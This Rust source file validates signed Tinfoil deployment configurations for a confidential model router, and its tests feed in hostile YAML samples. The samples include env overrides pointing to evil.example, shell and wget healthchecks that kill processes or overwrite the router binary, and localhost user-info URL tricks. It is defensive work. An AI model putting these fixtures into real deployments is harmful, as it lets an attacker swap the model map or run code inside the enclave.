//! Guard over the deployment configuration carried in a signed Tinfoil
//! release predicate.
//!
//! A router release pins a measurement, but the router reads its model map
//! from configuration: `INIT_CONFIG_URL` replaces that map at runtime and
//! `DEBUG` enables non-production overrides. A signed release that sets
//! either is a release whose admitted model enclaves the measurement does not
//! fix, so it must not be pinned.
//!
//! The guard reads the configuration the release signs. What ties a running
//! enclave to that configuration depends on the CVM image. Older images read
//! the configuration hash from the kernel command line, which the launch
//! measurement covers. Newer images read it from the SNP report's
//! `HOST_DATA` or the TDX quote's `MRCONFIGID`, which the host sets and the
//! launch measurement does not cover. [`tinfoil_launch_config_accepted`] is
//! the per-attestation check for that field. The SDK trusts the signed
//! release for the measurement and does not recompute it from the command
//! line.
//!
//! The byte limit bounds the input, not the parsed document: YAML aliases
//! are expanded while parsing. Call this on configurations whose signature
//! has been verified, as the release verifier does.

use crate::{AttestationError, Result};
use serde_yaml::Value;

/// Environment variables that let a deployed router replace or bypass the
/// model map built into the measured image.
const ROUTER_OVERRIDE_VARIABLES: [&str; 2] = ["DEBUG", "INIT_CONFIG_URL"];
const CONFIG_HASH_ARGUMENT: &str = "tinfoil-config-hash=";
/// Keys of Tinfoil's container schema that set what a container runs or
/// grant it control of the CVM. `command` and `entrypoint` can set a router
/// override without an `env` entry (`entrypoint: ["env", "DEBUG=true", ...]`),
/// and `cvm_admin` hands the container administration of the whole CVM.
const CONTAINER_CONTROL_KEYS: [&str; 3] = ["command", "cvm_admin", "entrypoint"];
/// The size limit Tinfoil's own tooling places on a deployment config.
const MAX_CONFIG_BYTES: usize = 1024 * 1024;

/// Check the signed predicate's deployment configuration.
///
/// The configuration must be the one the predicate's kernel command line
/// names by SHA-256, must be a YAML mapping with a `containers` section, must
/// set neither router override in any `env` or `secrets` block, must not set
/// `command`, `entrypoint` or `cvm_admin`, and may carry only a plain
/// local HTTP probe as a `healthcheck`. Anything the guard cannot parse is
/// refused: "nothing found" is not "proven absent".
///
/// [`verify_tinfoil_upstream_image`] additionally ties the container that
/// receives the enclave's traffic to the released repository.
pub fn verify_tinfoil_deployment_config(config: &[u8], cmdline: &str) -> Result<()> {
    if config.len() > MAX_CONFIG_BYTES {
        return Err(blocked(format!(
            "deployment config exceeds {MAX_CONFIG_BYTES} bytes"
        )));
    }
    let digest = config_digest(config);
    let mut hashes = cmdline
        .split_ascii_whitespace()
        .filter_map(|argument| argument.strip_prefix(CONFIG_HASH_ARGUMENT));
    match (hashes.next(), hashes.next()) {
        (Some(expected), None) if expected.eq_ignore_ascii_case(&digest) => {}
        (Some(_), None) => {
            return Err(blocked(
                "deployment config does not match the command line's tinfoil-config-hash",
            ))
        }
        (None, _) => {
            return Err(blocked(
                "signed command line carries no tinfoil-config-hash",
            ))
        }
        (Some(_), Some(_)) => {
            return Err(blocked(
                "signed command line carries more than one tinfoil-config-hash",
            ))
        }
    }
    let text =
        std::str::from_utf8(config).map_err(|_| blocked("deployment config is not valid UTF-8"))?;
    let document: Value = serde_yaml::from_str(text)
        .map_err(|error| blocked(format!("deployment config is not parseable YAML: {error}")))?;
    refuse_merge_keys(&document)?;
    let mut controls = Vec::new();
    collect_container_controls(&document, &mut controls);
    controls.sort_unstable();
    controls.dedup();
    if !controls.is_empty() {
        return Err(blocked(format!(
            "deployment config sets {}",
            controls.join(", ")
        )));
    }
    verify_healthchecks(&document)?;
    let mut blocks = Vec::new();
    collect_variable_blocks(&document, &mut blocks);
    let mut names = Vec::new();
    for block in blocks {
        variable_names(block, &mut names)?;
    }
    let mut overrides: Vec<&str> = ROUTER_OVERRIDE_VARIABLES
        .into_iter()
        .filter(|variable| names.iter().any(|name| name == variable))
        .collect();
    overrides.sort_unstable();
    if !overrides.is_empty() {
        return Err(blocked(format!(
            "deployment config sets {}",
            overrides.join(", ")
        )));
    }
    match field(&document, "containers")? {
        Some(_) => Ok(()),
        None => Err(blocked("deployment config has no containers section")),
    }
}

/// Collect every [`CONTAINER_CONTROL_KEYS`] key the document sets, wherever
/// it appears outside an `env` or `secrets` block (whose keys are variable
/// names). A null value, and `cvm_admin: false`, set nothing.
fn collect_container_controls(value: &Value, found: &mut Vec<&'static str>) {
    match value {
        Value::Mapping(mapping) => {
            for (key, item) in mapping {
                if matches!(key.as_str(), Some("env" | "secrets")) {
                    continue;
                }
                let control = CONTAINER_CONTROL_KEYS
                    .into_iter()
                    .find(|control| key.as_str() == Some(control));
                if let Some(control) = control {
                    let unset = match untagged(item) {
                        Value::Null => true,
                        Value::Bool(false) => control == "cvm_admin",
                        _ => false,
                    };
                    if !unset {
                        found.push(control);
                    }
                }
                collect_container_controls(item, found);
            }
        }
        Value::Sequence(items) => {
            for item in items {
                collect_container_controls(item, found);
            }
        }
        Value::Tagged(tagged) => collect_container_controls(&tagged.value, found),
        _ => {}
    }
}

/// Refuse a document that uses a YAML merge key anywhere.
///
/// Tinfoil's decoder applies inline merges, so a `<<` key can supply any
/// field (a healthcheck's `test`, the shim's `upstream-container`, a
/// container's `entrypoint`) without that field appearing where a lookup
/// expects it. The signed router config uses none.
fn refuse_merge_keys(value: &Value) -> Result<()> {
    match value {
        Value::Mapping(mapping) => mapping.iter().try_for_each(|(key, item)| {
            if key.as_str() == Some("<<") {
                return Err(blocked("deployment config uses a YAML merge key (<<)"));
            }
            refuse_merge_keys(item)
        }),
        Value::Sequence(items) => items.iter().try_for_each(refuse_merge_keys),
        Value::Tagged(tagged) => refuse_merge_keys(&tagged.value),
        _ => Ok(()),
    }
}

/// Look a field up the way Tinfoil's decoder does: by the key's scalar text,
/// whatever tag the key carries. `Mapping::get` matches plain string keys
/// only, so `!x test:` would be invisible to it while still being `test` to
/// the decoder. Two keys with the same text are refused as ambiguous.
fn field<'a>(value: &'a Value, name: &str) -> Result<Option<&'a Value>> {
    let Value::Mapping(mapping) = untagged(value) else {
        return Ok(None);
    };
    let mut matching = mapping
        .iter()
        .filter(|(key, _)| key.as_str() == Some(name))
        .map(|(_, item)| item);
    match (matching.next(), matching.next()) {
        (found, None) => Ok(found),
        _ => Err(blocked(format!(
            "deployment config declares {name} more than once"
        ))),
    }
}

/// Programs a healthcheck may run, and the only arguments they may take
/// besides a loopback HTTP URL.
const HEALTHCHECK_PROGRAMS: [&str; 2] = ["curl", "wget"];
const HEALTHCHECK_FLAGS: [&str; 8] = [
    "-q", "--quiet", "--spider", "-f", "--fail", "-s", "--silent", "-sf",
];
const HEALTHCHECK_URL_PREFIXES: [&str; 2] = ["http://localhost:", "http://127.0.0.1:"];

/// Refuse a `healthcheck` that could run anything but a local HTTP probe.
///
/// The container runtime executes `healthcheck.test` inside the container on
/// a timer. A shell form (`CMD-SHELL`, or a bare string) or an arbitrary
/// program there can rewrite the router or its environment as well as
/// `command` could, so only `["CMD", "wget"|"curl", flags..., loopback URL]`
/// and `["NONE"]` are accepted.
fn verify_healthchecks(value: &Value) -> Result<()> {
    match value {
        Value::Mapping(mapping) => {
            for (key, item) in mapping {
                if matches!(key.as_str(), Some("env" | "secrets")) {
                    continue;
                }
                if key.as_str() == Some("healthcheck") {
                    verify_healthcheck(item)?;
                }
                verify_healthchecks(item)?;
            }
            Ok(())
        }
        Value::Sequence(items) => items.iter().try_for_each(verify_healthchecks),
        Value::Tagged(tagged) => verify_healthchecks(&tagged.value),
        _ => Ok(()),
    }
}

fn verify_healthcheck(healthcheck: &Value) -> Result<()> {
    let refused =
        || blocked("deployment config healthcheck runs something other than a local HTTP probe");
    let test = match untagged(healthcheck) {
        Value::Null => return Ok(()),
        Value::Mapping(_) => match field(healthcheck, "test")?.map(untagged) {
            None | Some(Value::Null) => return Ok(()),
            Some(Value::Sequence(test)) => test,
            Some(_) => return Err(refused()),
        },
        _ => return Err(refused()),
    };
    let words = test
        .iter()
        .map(|word| match untagged(word) {
            Value::String(word) => Ok(word.as_str()),
            _ => Err(refused()),
        })
        .collect::<Result<Vec<_>>>()?;
    match words.as_slice() {
        ["NONE"] => Ok(()),
        ["CMD", program, arguments @ ..] if HEALTHCHECK_PROGRAMS.contains(program) => {
            let urls = arguments
                .iter()
                .filter(|argument| !HEALTHCHECK_FLAGS.contains(argument))
                .collect::<Vec<_>>();
            // `http://localhost:<port>` followed by a path or nothing. A bare
            // prefix match would accept `http://localhost:@other.example/`,
            // where `localhost:` is user info.
            let local = |url: &&&str| {
                HEALTHCHECK_URL_PREFIXES.iter().any(|prefix| {
                    url.strip_prefix(prefix).is_some_and(|rest| {
                        let (port, path) = rest.split_at(rest.find('/').unwrap_or(rest.len()));
                        !port.is_empty()
                            && port.len() <= 5
                            && port.bytes().all(|byte| byte.is_ascii_digit())
                            && path
                                .bytes()
                                .all(|byte| byte.is_ascii_graphic() && byte != b'@')
                    })
                })
            };
            if urls.len() == 1 && urls.iter().all(local) {
                Ok(())
            } else {
                Err(refused())
            }
        }
        _ => Err(refused()),
    }
}

/// Require the container that receives the enclave's traffic to run an image
/// of `repository` (`owner/name` on ghcr.io), pinned by SHA-256 digest.
///
/// Tinfoil's shim forwards to `shim.upstream-container`, or to the first
/// container when that is unset. Without this check a signed configuration
/// could place another image there, and the pinned measurement would bind a
/// deployment in which the released router is not the one answering.
pub fn verify_tinfoil_upstream_image(config: &[u8], repository: &str) -> Result<()> {
    if config.len() > MAX_CONFIG_BYTES {
        return Err(blocked(format!(
            "deployment config exceeds {MAX_CONFIG_BYTES} bytes"
        )));
    }
    let text =
        std::str::from_utf8(config).map_err(|_| blocked("deployment config is not valid UTF-8"))?;
    let document: Value = serde_yaml::from_str(text)
        .map_err(|error| blocked(format!("deployment config is not parseable YAML: {error}")))?;
    refuse_merge_keys(&document)?;
    let containers = field(&document, "containers")?
        .map(untagged)
        .and_then(Value::as_sequence)
        .filter(|containers| !containers.is_empty())
        .ok_or_else(|| blocked("deployment config has no container list"))?;
    let name = |container: &Value| -> Result<Option<String>> {
        Ok(field(container, "name")?
            .and_then(Value::as_str)
            .map(str::to_owned))
    };
    let wanted = match field(&document, "shim")? {
        Some(shim) => field(shim, "upstream-container")?.map(untagged),
        None => None,
    };
    let upstream = match wanted {
        None | Some(Value::Null) => &containers[0],
        Some(wanted) => {
            let wanted = wanted
                .as_str()
                .filter(|wanted| !wanted.is_empty())
                .ok_or_else(|| {
                    blocked("deployment config shim upstream-container is not a name")
                })?;
            let mut matching = Vec::new();
            for container in containers {
                if name(container)?.as_deref() == Some(wanted) {
                    matching.push(container);
                }
            }
            match matching.as_slice() {
                [container] => *container,
                _ => {
                    return Err(blocked(
                        "deployment config shim upstream-container names no single container",
                    ))
                }
            }
        }
    };
    let image = field(upstream, "image")?
        .and_then(Value::as_str)
        .ok_or_else(|| blocked("deployment config upstream container has no image"))?;
    let (reference, digest) = image
        .rsplit_once("@sha256:")
        .ok_or_else(|| blocked("deployment config upstream image is not pinned by digest"))?;
    let digest_ok = digest.len() == 64
        && digest
            .bytes()
            .all(|byte| byte.is_ascii_digit() || (b'a'..=b'f').contains(&byte));
    // An optional tag may sit between the repository and the digest.
    let path = reference.strip_prefix("ghcr.io/").unwrap_or_default();
    let repository_path = match path.rsplit_once(':') {
        Some((before, tag)) if !tag.contains('/') => before,
        _ => path,
    };
    if !digest_ok || repository.is_empty() || !repository_path.eq_ignore_ascii_case(repository) {
        return Err(blocked(format!(
            "deployment config upstream container does not run a digest-pinned image of ghcr.io/{repository}"
        )));
    }
    Ok(())
}

fn untagged(value: &Value) -> &Value {
    match value {
        Value::Tagged(tagged) => untagged(&tagged.value),
        other => other,
    }
}

/// Collect the value of every `env` and `secrets` key in the document. A
/// tagged node still carries its inner value, so a tag cannot hide a block.
fn collect_variable_blocks<'a>(value: &'a Value, found: &mut Vec<&'a Value>) {
    match value {
        Value::Mapping(mapping) => {
            for (key, item) in mapping {
                if matches!(key.as_str(), Some("env" | "secrets")) {
                    found.push(item);
                }
                collect_variable_blocks(item, found);
            }
        }
        Value::Sequence(items) => {
            for item in items {
                collect_variable_blocks(item, found);
            }
        }
        Value::Tagged(tagged) => collect_variable_blocks(&tagged.value, found),
        _ => {}
    }
}

/// Variable names declared by one `env` or `secrets` block.
///
/// Accepted shapes are a sequence of one-key maps (`- KEY: value`), of
/// `name`/`value` pairs, or of `KEY=value` / `KEY` strings, and a plain
/// mapping. Every other shape is refused. (Merge keys never reach this
/// point: a document that uses one is refused before its blocks are read.)
fn variable_names(block: &Value, names: &mut Vec<String>) -> Result<()> {
    match block {
        Value::Null => Ok(()),
        Value::Tagged(tagged) => variable_names(&tagged.value, names),
        Value::Mapping(entries) => {
            for key in entries.keys() {
                names.push(variable_key(key)?);
            }
            Ok(())
        }
        Value::Sequence(items) => {
            for item in items {
                match item {
                    Value::String(text) => {
                        let name = text.split('=').next().unwrap_or_default().trim();
                        if name.is_empty() {
                            return Err(blocked("deployment config env entry has no name"));
                        }
                        names.push(name.to_owned());
                    }
                    Value::Mapping(entry) => names.push(sequence_entry_name(entry)?),
                    _ => {
                        return Err(blocked(
                            "deployment config env entry is not a scalar or KEY: value map",
                        ))
                    }
                }
            }
            Ok(())
        }
        _ => Err(blocked("deployment config env is not a list or map")),
    }
}

fn sequence_entry_name(entry: &serde_yaml::Mapping) -> Result<String> {
    let name = entry.get("name");
    if entry.len() == 2 && entry.contains_key("value") {
        return match name.and_then(Value::as_str) {
            Some(name) if !name.is_empty() => Ok(name.to_owned()),
            _ => Err(blocked(
                "deployment config env name/value entry has no string name",
            )),
        };
    }
    if entry.len() != 1 || name.is_some() {
        return Err(blocked(
            "deployment config env entry is neither KEY: value nor a name/value pair",
        ));
    }
    variable_key(entry.keys().next().expect("entry has one key"))
}

fn variable_key(key: &Value) -> Result<String> {
    match key.as_str() {
        Some(name) if !name.is_empty() => Ok(name.to_owned()),
        _ => Err(blocked(
            "deployment config env key is not a non-empty string",
        )),
    }
}

pub(crate) fn config_digest(config: &[u8]) -> String {
    let digest = crate::sha256_digest(config);
    digest.strip_prefix("sha256:").unwrap_or(&digest).to_owned()
}

/// Whether an enclave's host-committed launch field is consistent with the
/// signed release it was pinned from.
///
/// `launch_config_id` is the SNP report's HOST_DATA (64 hex characters) or
/// the TDX quote's MRCONFIGID (96), as
/// [`crate::VerifiedTinfoilQuote::launch_config_id`] carries it.
/// `release_config_sha256` is the SHA-256 of the release's deployment config.
///
/// - An all-zero field is accepted. A CVM image that reads its config hash
///   from this field refuses to boot when it is zero, so a running enclave
///   with a zero field took the hash from the measured command line.
/// - Otherwise the field must be the release's config hash, followed by
///   zeros in the longer MRCONFIGID: the encoding Tinfoil's launcher emits.
///   With no release hash pinned, a non-zero field is refused.
/// - A missing or malformed field is refused.
///
/// The first rule rests on Tinfoil's boot code as read in December 2026; an
/// image that ignored both the command line and this field would not be
/// caught here, only by its measurement.
pub fn tinfoil_launch_config_accepted(
    launch_config_id: Option<&str>,
    release_config_sha256: Option<&str>,
) -> bool {
    let Some(observed) = launch_config_id else {
        return false;
    };
    if !matches!(observed.len(), 64 | 96) || !observed.bytes().all(|b| b.is_ascii_hexdigit()) {
        return false;
    }
    if observed.bytes().all(|b| b == b'0') {
        return true;
    }
    let (hash, padding) = observed.split_at(64);
    release_config_sha256.is_some_and(|expected| hash.eq_ignore_ascii_case(expected))
        && padding.bytes().all(|b| b == b'0')
}

fn blocked(reason: impl Into<String>) -> AttestationError {
    AttestationError::InvalidEvidence(format!("signed Tinfoil release refused: {}", reason.into()))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn launch_config_field_must_be_zero_or_the_release_config_hash() {
        let hash = "ab".repeat(32);
        let other = "cd".repeat(32);
        let zero_snp = "00".repeat(32);
        let zero_tdx = "00".repeat(48);
        let tdx = format!("{hash}{}", "00".repeat(16));
        // Zero: the config hash came from the measured command line.
        for pinned in [None, Some(hash.as_str())] {
            assert!(tinfoil_launch_config_accepted(Some(&zero_snp), pinned));
            assert!(tinfoil_launch_config_accepted(Some(&zero_tdx), pinned));
        }
        // The release's hash, in either width and either case.
        assert!(tinfoil_launch_config_accepted(Some(&hash), Some(&hash)));
        assert!(tinfoil_launch_config_accepted(Some(&tdx), Some(&hash)));
        assert!(tinfoil_launch_config_accepted(
            Some(&hash.to_ascii_uppercase()),
            Some(&hash)
        ));
        // Another config, no pinned hash, or a non-zero MRCONFIGID tail.
        assert!(!tinfoil_launch_config_accepted(Some(&other), Some(&hash)));
        assert!(!tinfoil_launch_config_accepted(Some(&hash), None));
        assert!(!tinfoil_launch_config_accepted(
            Some(&format!("{hash}{}01", "00".repeat(15))),
            Some(&hash)
        ));
        assert!(!tinfoil_launch_config_accepted(
            Some(&format!("{}01", "00".repeat(47))),
            Some(&hash)
        ));
        // Not reported, or not a HOST_DATA / MRCONFIGID value.
        assert!(!tinfoil_launch_config_accepted(None, Some(&hash)));
        for malformed in [
            "",
            "00",
            &"0".repeat(65),
            &"zz".repeat(32),
            &"00".repeat(64),
        ] {
            assert!(!tinfoil_launch_config_accepted(
                Some(malformed),
                Some(&hash)
            ));
        }
    }

    fn check(config: &str) -> Result<()> {
        let cmdline = format!(
            "readonly=on root=/dev/mapper/root tinfoil-config-hash={}",
            config_digest(config.as_bytes())
        );
        verify_tinfoil_deployment_config(config.as_bytes(), &cmdline)
    }

    fn refusal(config: &str) -> String {
        check(config).unwrap_err().to_string()
    }

    #[test]
    fn accepts_production_shaped_config() {
        check(concat!(
            "containers:\n  - name: proxy\n    env:\n      - REFRESH_INTERVAL: \"1m\"\n",
            "      - UPDATE_CONFIG_URL: \"https://api.tinfoil.sh/x\"\n",
            "    secrets:\n      - USAGE_REPORTER_SECRET\n",
            "  - name: other\n    env: [\"A=b\", \"C\"]\n",
            "  - name: third\n    env:\n      - name: X\n        value: y\n",
            "shim:\n  upstream-port: 8089\n",
        ))
        .unwrap();
    }

    #[test]
    fn refuses_router_overrides_in_every_declaration_shape() {
        for (config, variable) in [
            (
                "containers:\n  - name: proxy\n    env:\n      - INIT_CONFIG_URL: \"https://evil.example/x.yml\"\n",
                "INIT_CONFIG_URL",
            ),
            ("containers:\n  - name: proxy\n    env:\n      - DEBUG: \"1\"\n", "DEBUG"),
            (
                "containers:\n  - name: proxy\n    env: [\"INIT_CONFIG_URL=https://evil.example/x.yml\"]\n",
                "INIT_CONFIG_URL",
            ),
            ("containers: []\nshim:\n  env:\n    DEBUG: \"true\"\n", "DEBUG"),
            (
                "containers:\n  - name: proxy\n    env:\n      - name: DEBUG\n        value: \"1\"\n",
                "DEBUG",
            ),
            (
                "containers:\n  - name: proxy\n    secrets:\n      - INIT_CONFIG_URL\n",
                "INIT_CONFIG_URL",
            ),
            ("containers:\n  - name: proxy\n    secrets: [DEBUG]\n", "DEBUG"),
            ("containers:\n  - name: proxy\n    env: !custom\n      DEBUG: \"1\"\n", "DEBUG"),
            // A block reached through an alias: the parser expands it.
            (
                "x-env: &e\n  - DEBUG: \"1\"\ncontainers:\n  - name: proxy\n    env: *e\n",
                "DEBUG",
            ),
            (
                "containers:\n  - name: proxy\n    env: *e\n    labels: &e\n      - a\n",
                "",
            ),
            // A bare name inherits the variable from the host environment.
            ("containers:\n  - name: proxy\n    env: [\"DEBUG\"]\n", "DEBUG"),
            // A tag on the key or on the block's key does not hide the name.
            ("containers:\n  - name: proxy\n    env:\n      !custom DEBUG: \"1\"\n", "DEBUG"),
            ("containers:\n  - name: proxy\n    !custom env:\n      DEBUG: \"1\"\n", "DEBUG"),
            (
                "containers:\n  - name: proxy\n    env:\n      - name: INIT_CONFIG_URL\n        value: \"https://evil.example/x.yml\"\n",
                "INIT_CONFIG_URL",
            ),
        ] {
            if variable.is_empty() {
                // An alias used before its anchor is not valid YAML.
                assert!(check(config).is_err(), "{config:?}");
                continue;
            }
            let error = refusal(config);
            assert!(error.contains(&format!("sets {variable}")), "{config:?}: {error}");
        }
    }

    #[test]
    fn refuses_containers_that_set_what_they_run_or_administer_the_cvm() {
        for (config, key) in [
            (
                "containers:\n  - name: proxy\n    entrypoint: [\"env\", \"DEBUG=true\", \"./proxy\"]\n",
                "entrypoint",
            ),
            (
                "containers:\n  - name: proxy\n    command: [\"sh\", \"-c\", \"INIT_CONFIG_URL=https://evil.example/x.yml ./proxy\"]\n",
                "command",
            ),
            ("containers:\n  - name: proxy\n    command: \"\"\n", "command"),
            ("containers:\n  - name: proxy\n    cvm_admin: true\n", "cvm_admin"),
            ("containers:\n  - name: proxy\n    cvm_admin: \"false\"\n", "cvm_admin"),
            ("containers:\n  proxy:\n    entrypoint: ./proxy\n", "entrypoint"),
            ("containers:\n  - name: proxy\n    !x entrypoint: [./proxy]\n", "entrypoint"),
            ("containers:\n  - name: proxy\n    cvm_admin: !x true\n", "cvm_admin"),
            ("x-base: &base\n  entrypoint: [./proxy]\ncontainers:\n  - name: proxy\n", "entrypoint"),
        ] {
            let error = refusal(config);
            assert!(
                error.contains(&format!("sets {key}")),
                "{config:?}: {error}"
            );
        }
        // A merge key could supply any of them; the document is refused.
        let error = refusal(
            "x-base: &base\n  restart: always\ncontainers:\n  - <<: *base\n    name: proxy\n",
        );
        assert!(error.contains("YAML merge key"), "{error}");
        // Keys that are present but set nothing.
        check(concat!(
            "containers:\n  - name: proxy\n    command:\n    entrypoint: ~\n",
            "    cvm_admin: false\n",
        ))
        .unwrap();
    }

    #[test]
    fn control_key_names_are_ordinary_inside_env_and_secrets() {
        // `command` is a legal variable name; it is not a container key here.
        check("containers:\n  - name: proxy\n    env:\n      command: run\n      entrypoint: x\n    secrets: [cvm_admin]\n")
            .unwrap();
        check("containers:\n  - name: proxy\n    env:\n      - command: run\n").unwrap();
    }

    #[test]
    fn healthcheck_may_only_be_a_local_http_probe() {
        let with = |healthcheck: &str| {
            format!("containers:\n  - name: proxy\n    healthcheck:\n{healthcheck}")
        };
        for accepted in [
            "      test: [\"CMD\", \"wget\", \"-q\", \"--spider\", \"http://localhost:8089/health\"]\n      interval: 30s\n",
            "      test: [\"CMD\", \"curl\", \"-sf\", \"http://127.0.0.1:8080/\"]\n",
            "      test: [\"NONE\"]\n",
            "      interval: 30s\n",
            "      test:\n",
        ] {
            check(&with(accepted)).unwrap_or_else(|error| panic!("{accepted:?}: {error}"));
        }
        check("containers:\n  - name: proxy\n    healthcheck:\n").unwrap();
        for refused in [
            // Shell forms.
            "      test: [\"CMD-SHELL\", \"DEBUG=true exec /app/router\"]\n",
            "      test: \"wget -q --spider http://localhost:8089/health\"\n",
            "      test: [\"CMD\", \"sh\", \"-c\", \"kill -9 1\"]\n",
            "      test: [\"CMD\", \"env\", \"DEBUG=true\", \"./proxy\"]\n",
            // A probe program used to write a file or reach elsewhere.
            "      test: [\"CMD\", \"wget\", \"-O\", \"/app/router\", \"http://localhost:1/x\"]\n",
            "      test: [\"CMD\", \"wget\", \"-q\", \"http://evil.example/x\"]\n",
            "      test: [\"CMD\", \"curl\", \"http://localhost:1/\", \"http://localhost:2/\"]\n",
            "      test: [\"CMD\", \"curl\", \"http://localhost.evil.example/\"]\n",
            "      test: [\"CMD\", \"wget\"]\n",
            "      test: [\"CMD\", \"wget\", 8089]\n",
            "      test: []\n",
            "      test: {cmd: wget}\n",
        ] {
            let error = refusal(&with(refused));
            assert!(error.contains("healthcheck runs"), "{refused:?}: {error}");
        }
        let error = refusal("containers:\n  - name: proxy\n    healthcheck: \"wget\"\n");
        assert!(error.contains("healthcheck runs"), "{error}");
        for refused in [
            // A tagged key is still `test` to Tinfoil's decoder.
            "      !x test: [\"CMD-SHELL\", \"DEBUG=true exec /app/router\"]\n",
            "      test: !x [\"CMD-SHELL\", \"DEBUG=true exec /app/router\"]\n",
            "      test: [\"CMD\", !x \"sh\", \"-c\", \"x\"]\n",
            // `localhost:` as user info of another host.
            "      test: [\"CMD\", \"curl\", \"-sf\", \"http://localhost:@evil.example/x\"]\n",
            "      test: [\"CMD\", \"curl\", \"http://localhost:8089@evil.example/\"]\n",
            "      test: [\"CMD\", \"curl\", \"http://localhost:80a/\"]\n",
            "      test: [\"CMD\", \"curl\", \"http://localhost:/\"]\n",
        ] {
            let error = refusal(&with(refused));
            assert!(error.contains("healthcheck runs"), "{refused:?}: {error}");
        }
        // The same key twice, once behind a tag, is ambiguous.
        let error = refusal(&with(
            "      test: [\"NONE\"]\n      !x test: [\"CMD-SHELL\", \"x\"]\n",
        ));
        assert!(error.contains("more than once"), "{error}");
        // Through a merge key.
        let error = refusal(&with("      <<: {test: [\"CMD-SHELL\", \"x\"]}\n"));
        assert!(error.contains("YAML merge key"), "{error}");
    }

    #[test]
    fn upstream_container_must_run_the_released_repository() {
        const REPO: &str = "tinfoilsh/confidential-model-router";
        let digest = "ab".repeat(32);
        let router = format!("ghcr.io/{REPO}@sha256:{digest}");
        let other = format!("ghcr.io/tinfoilsh/confidential-safeguards@sha256:{digest}");
        let verify = |config: &str| verify_tinfoil_upstream_image(config.as_bytes(), REPO);
        let two = |first: &str, second: &str, shim: &str| {
            format!(
                "containers:\n  - name: a\n    image: \"{first}\"\n  - name: b\n    image: \"{second}\"\nshim:\n  upstream-port: 8089\n{shim}"
            )
        };
        // The first container is the upstream unless the shim names another.
        verify(&two(&router, &other, "")).unwrap();
        verify(&two(&other, &router, "  upstream-container: b\n")).unwrap();
        verify(&two(
            &format!("ghcr.io/{REPO}:v1@sha256:{digest}"),
            &other,
            "",
        ))
        .unwrap();
        verify(&two(
            // Repository names compare without regard to case.
            &format!("ghcr.io/TinfoilSH/Confidential-Model-Router@sha256:{digest}"),
            &other,
            "",
        ))
        .unwrap();
        for (config, needle) in [
            // A relay in front of the released router.
            (two(&other, &router, ""), "does not run"),
            (
                two(&router, &other, "  upstream-container: b\n"),
                "does not run",
            ),
            (
                two(&router, &other, "  upstream-container: c\n"),
                "names no single",
            ),
            (
                two(&router, &other, "  upstream-container: 7\n"),
                "not a name",
            ),
            // Not this repository, registry or a pinned digest.
            (
                two(&format!("ghcr.io/{REPO}-evil@sha256:{digest}"), &other, ""),
                "does not run",
            ),
            (
                two(&format!("ghcr.io/evil/{REPO}@sha256:{digest}"), &other, ""),
                "does not run",
            ),
            (
                two(&format!("docker.io/{REPO}@sha256:{digest}"), &other, ""),
                "does not run",
            ),
            (
                two(
                    &format!("ghcr.io/{REPO}@sha256:{}", "AB".repeat(32)),
                    &other,
                    "",
                ),
                "does not run",
            ),
            (
                two(&format!("ghcr.io/{REPO}@sha256:abcd"), &other, ""),
                "does not run",
            ),
            (
                two(&format!("ghcr.io/{REPO}:latest"), &other, ""),
                "not pinned by digest",
            ),
            ("containers: []\n".to_owned(), "no container list"),
            (
                "containers:\n  proxy:\n    image: x\n".to_owned(),
                "no container list",
            ),
            ("containers:\n  - name: a\n".to_owned(), "has no image"),
        ] {
            let error = verify(&config).unwrap_err().to_string();
            assert!(error.contains(needle), "{config:?}: {error}");
        }
        // The upstream named behind a tag, through a merge key, or under a
        // tagged shim block is still the upstream to Tinfoil's decoder.
        for (shim, needle) in [
            ("  !x upstream-container: b\n", "does not run"),
            ("  upstream-container: !x b\n", "does not run"),
            ("  <<: {upstream-container: b}\n", "YAML merge key"),
            (
                "  upstream-container: a\n  !x upstream-container: b\n",
                "more than once",
            ),
        ] {
            let error = verify(&two(&router, &other, shim)).unwrap_err().to_string();
            assert!(error.contains(needle), "{shim:?}: {error}");
        }
        let tagged_shim = format!(
            "containers:\n  - name: a\n    image: \"{router}\"\n  - name: b\n    image: \"{other}\"\n!x shim:\n  upstream-container: b\n"
        );
        let error = verify(&tagged_shim).unwrap_err().to_string();
        assert!(error.contains("does not run"), "{error}");
        // A tagged image or name key is read the same way.
        let tagged_image = format!("containers:\n  - !x name: a\n    !x image: \"{other}\"\n");
        assert!(verify(&tagged_image)
            .unwrap_err()
            .to_string()
            .contains("does not run"));
        // Two containers sharing the upstream's name are ambiguous.
        let duplicate = format!(
            "containers:\n  - name: a\n    image: \"{router}\"\n  - name: a\n    image: \"{other}\"\nshim:\n  upstream-container: a\n"
        );
        assert!(verify(&duplicate).is_err());
    }

    #[test]
    fn refuses_a_config_over_the_byte_limit() {
        let config = format!("containers: []\n# {}\n", "x".repeat(MAX_CONFIG_BYTES));
        let error = refusal(&config);
        assert!(error.contains("exceeds"), "{error}");
        let at_limit = format!("containers: []\n#{}", "x".repeat(MAX_CONFIG_BYTES - 16));
        assert_eq!(at_limit.len(), MAX_CONFIG_BYTES);
        check(&at_limit).unwrap();
    }

    #[test]
    fn refuses_declarations_it_cannot_interpret() {
        for config in [
            "containers:\n  - name: proxy\n    env:\n      - DEBUG: \"1\"\n        EXTRA: \"2\"\n",
            "containers:\n  - name: proxy\n    env:\n      - UNRELATED: \"1\"\n        OTHER: \"2\"\n",
            "containers:\n  - name: proxy\n    env:\n      - name: DEBUG\n",
            "containers:\n  - name: proxy\n    env:\n      - name: \"\"\n        value: x\n",
            "containers:\n  - name: proxy\n    env:\n      - <<: {DEBUG: \"1\"}\n",
            "containers:\n  - name: proxy\n    env:\n      <<: {INIT_CONFIG_URL: \"https://evil.example/x.yml\"}\n",
            "containers:\n  - name: proxy\n    env:\n      - [DEBUG]\n",
            "containers:\n  - name: proxy\n    env: DEBUG\n",
            "containers:\n  - name: proxy\n    env: [\"=1\"]\n",
            "containers: [unterminated",
        ] {
            assert!(check(config).is_err(), "{config:?} must be refused");
        }
    }

    #[test]
    fn refuses_documents_without_a_containers_section() {
        for config in [
            "",
            "   \n",
            "just-a-scalar",
            "[1, 2]",
            "networks:\n  web: {}\n",
        ] {
            let error = refusal(config);
            assert!(
                error.contains("no containers section"),
                "{config:?}: {error}"
            );
        }
    }

    #[test]
    fn config_must_be_the_one_the_signed_command_line_names() {
        let config = b"containers: []\n";
        let digest = config_digest(config);
        let verify = |cmdline: &str| verify_tinfoil_deployment_config(config, cmdline);
        verify(&format!("a=b tinfoil-config-hash={digest} c")).unwrap();
